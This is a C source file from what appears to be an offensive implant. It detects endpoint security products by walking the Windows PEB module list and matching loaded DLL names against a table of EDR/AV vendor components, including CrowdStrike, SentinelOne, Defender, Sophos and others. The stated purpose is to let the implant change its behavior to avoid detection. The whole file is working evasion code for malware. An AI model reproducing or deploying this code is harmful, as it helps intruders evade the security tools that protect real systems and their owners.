/**
 * EDR / AV presence detection.
 *
 * Walks the PEB loader module list and matches loaded DLL names against a
 * table of known EDR/AV components. Returns a bitmask so the implant can
 * adapt its behavior (e.g. avoid noisy techniques when a given vendor is
 * resident). No API beyond the PEB walk is used.
 */

#include "edr.h"
#include <stdio.h>
#include <stddef.h>

static DWORD g_dwEdrMask = 0;

// Case-insensitive substring match (both strings are ASCII).
static BOOL StrContains(LPCSTR haystack, LPCSTR needle) {
    if (!haystack || !needle) return FALSE;

    SIZE_T nLen = 0;
    for (LPCSTR p = needle; *p; p++) nLen++;
    if (nLen == 0) return FALSE;

    for (LPCSTR p = haystack; *p; p++) {
        if (*p != *needle) continue;

        SIZE_T i = 0;
        while (i < nLen && p[i] != 0) {
            CHAR a = p[i];
            CHAR b = needle[i];
            if (a >= 'A' && a <= 'Z') a += 32;
            if (b >= 'A' && b <= 'Z') b += 32;
            if (a != b) break;
            i++;
        }
        if (i == nLen) return TRUE;
    }
    return FALSE;
}

typedef struct _EDR_PATTERN {
    DWORD       flag;
    LPCSTR      name;      // lower-case substring to match in a DLL name
} EDR_PATTERN;

static const EDR_PATTERN g_EdrPatterns[] = {
    { EDR_CROWDSTRIKE, "csagent"      },
    { EDR_CROWDSTRIKE, "crowdstrike"  },
    { EDR_SENTINELONE, "sentinelagent"},
    { EDR_SENTINELONE, "s1agent"      },
    { EDR_CARBONBLACK, "cbcore"       },
    { EDR_CARBONBLACK, "carbonblack"  },
    { EDR_DEFENDER,    "mpengine"     },
    { EDR_DEFENDER,    "mpclient"     },
    { EDR_CYLANCE,     "cylance"      },
    { EDR_ELASTIC,     "injectdll"    },
    { EDR_ELASTIC,     "elastic"      },
    { EDR_SOPHOS,      "sophosed"     },
    { EDR_SOPHOS,      "sophos"       },
    { EDR_TRENDMICRO,  "tmactmon"     },
    { EDR_MCAFEE,      "mcafeetam"    },
    { EDR_MCAFEE,      "mcafeent"     },
    { EDR_CORTEX,      "cyverak"      },
    { EDR_CORTEX,      "cortex"       },
    { EDR_FORTIEDR,    "fortiedr"     },
    { EDR_TANIUM,      "tanium"       },
};

typedef struct _EDR_NAME {
    DWORD       flag;
    LPCSTR      name;
} EDR_NAME;

static const EDR_NAME g_EdrNames[] = {
    { EDR_CROWDSTRIKE, "CrowdStrike" },
    { EDR_SENTINELONE, "SentinelOne" },
    { EDR_CARBONBLACK, "Carbon Black" },
    { EDR_DEFENDER,    "Microsoft Defender" },
    { EDR_CYLANCE,     "Cylance" },
    { EDR_ELASTIC,     "Elastic" },
    { EDR_SOPHOS,      "Sophos" },
    { EDR_TRENDMICRO,  "Trend Micro" },
    { EDR_MCAFEE,      "McAfee" },
    { EDR_CORTEX,      "Cortex XDR" },
    { EDR_FORTIEDR,    "FortiEDR" },
    { EDR_TANIUM,      "Tanium" },
};

// Convert a wide DLL name to a lower-case ASCII buffer.
static VOID WideToLowerAscii(PWCHAR pSrc, PCHAR pDst, INT nMax) {
    INT i = 0;
    while (pSrc[i] && i < nMax - 1) {
        WCHAR c = pSrc[i];
        if (c >= L'A' && c <= L'Z') c += 32;
        pDst[i] = (CHAR)(c < 256 ? c : '?');
        i++;
    }
    pDst[i] = 0;
}

DWORD DetectEdr(VOID) {
    DWORD dwDetected = 0;

#ifdef _WIN64
    PPEB pPeb = (PPEB)(__readgsqword(0x60));
#else
    PPEB pPeb = (PPEB)(__readfsdword(0x30));
#endif
    if (!pPeb || !pPeb->Ldr) {
        g_dwEdrMask = 0;
        return 0;
    }

    PLIST_ENTRY pHead = &pPeb->Ldr->InMemoryOrderModuleList;
    for (PLIST_ENTRY pEntry = pHead->Flink; pEntry != pHead; pEntry = pEntry->Flink) {
        // InMemoryOrderLinks is the second LIST_ENTRY of LDR_DATA_TABLE_ENTRY_FULL.
        PLDR_DATA_TABLE_ENTRY_FULL pDte = (PLDR_DATA_TABLE_ENTRY_FULL)(
            (PBYTE)pEntry - offsetof(LDR_DATA_TABLE_ENTRY_FULL, InMemoryOrderLinks));
        if (!pDte->DllBase || !pDte->BaseDllName.Buffer || pDte->BaseDllName.Length == 0)
            continue;

        CHAR szName[128];
        WideToLowerAscii(pDte->BaseDllName.Buffer, szName, sizeof(szName));

        for (SIZE_T i = 0; i < sizeof(g_EdrPatterns) / sizeof(g_EdrPatterns[0]); i++) {
            if (StrContains(szName, g_EdrPatterns[i].name)) {
                dwDetected |= g_EdrPatterns[i].flag;
            }
        }
    }

    g_dwEdrMask = dwDetected;
    return dwDetected;
}

DWORD GetEdrMask(VOID) {
    return g_dwEdrMask;
}

VOID EdrReport(VOID) {
    DWORD dwDetected = DetectEdr();

    if (dwDetected == 0) {
        IMPLANT_PRINT("    [*] EDR detection: none of the known EDR modules found\n");
        return;
    }

    for (SIZE_T i = 0; i < sizeof(g_EdrNames) / sizeof(g_EdrNames[0]); i++) {
        if (dwDetected & g_EdrNames[i].flag) {
            IMPLANT_PRINT("    [+] EDR detected: %s\n", g_EdrNames[i].name);
        }
    }
}
